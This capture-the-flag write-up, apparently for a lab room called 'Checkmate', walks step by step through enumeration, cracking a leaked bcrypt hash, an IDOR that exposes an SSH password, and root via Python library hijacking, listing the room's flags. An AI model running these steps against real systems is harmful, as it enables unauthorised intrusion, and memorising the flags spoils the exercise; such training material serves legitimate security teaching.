# Checkmate - Official Writeup

## Task 1: Opening Moves

### Nmap Scan
```bash
nmap -sC -sV -oN nmap_scan.txt <TARGET_IP>
```

Results:
- Port 22: OpenSSH
- Port 80: Apache httpd

### Directory Busting
```bash
gobuster dir -u http://<TARGET_IP> -w /usr/share/wordlists/dirb/common.txt
```

Key findings:
- `/backup/` — open directory listing
- `/admin/` — 403 Forbidden
- `/robots.txt` — confirms both directories

### Download the Backup
```bash
wget http://<TARGET_IP>/backup/db_backup.sql
```

---

## Task 2: Middle Game

### Crack the Hash
The SQL dump contains bcrypt hashes for three users. Save Bobby's hash to a file:

```bash
echo '$2y$10$...' > bobby_hash.txt
john bobby_hash.txt --wordlist=/usr/share/wordlists/rockyou.txt
```

Result: `bobby:chess123`

Magnus and Elena's hashes are strong and won't crack.

### IDOR Exploitation
1. Log in at `http://<TARGET_IP>/login.php` as `bobby:chess123`
2. You land on `dashboard.php?id=3`
3. Change the URL to `dashboard.php?id=1`
4. You can now see Magnus's profile including his **Private Notes**:
   > Note to self: SSH password is the same as my website password. Must change it later. Current password: Kn1ght_t0_e4!

---

## Task 3: Into the Endgame

### SSH Access
```bash
ssh magnus@<TARGET_IP>
# Password: Kn1ght_t0_e4!
```

### User Flag
```bash
cat ~/user.txt
# THM{p4wn_t0_e4}
```

### Enumeration
```bash
sudo -l
```

Output:
```
User magnus may run the following commands:
    (root) NOPASSWD: /usr/bin/python3 /opt/chessclub/backup.py
```

---

## Task 4: Checkmate

### Analyze the Script
```bash
cat /opt/chessclub/backup.py
```

The script imports `zipfile` and `os`. The directory `/opt/chessclub/` is writable by magnus.

### Python Library Hijacking
```bash
cat > /opt/chessclub/zipfile.py << 'EOF'
import os
os.system("/bin/bash")
EOF
```

### Get Root
```bash
sudo /usr/bin/python3 /opt/chessclub/backup.py
```

Python loads `zipfile.py` from the script's directory first, executing our payload as root.

### Root Flag
```bash
cat /root/root.txt
# THM{ch3ckm4t3_k1ng_d0wn}
```

### Cleanup (after getting the flag)
```bash
rm /opt/chessclub/zipfile.py
```
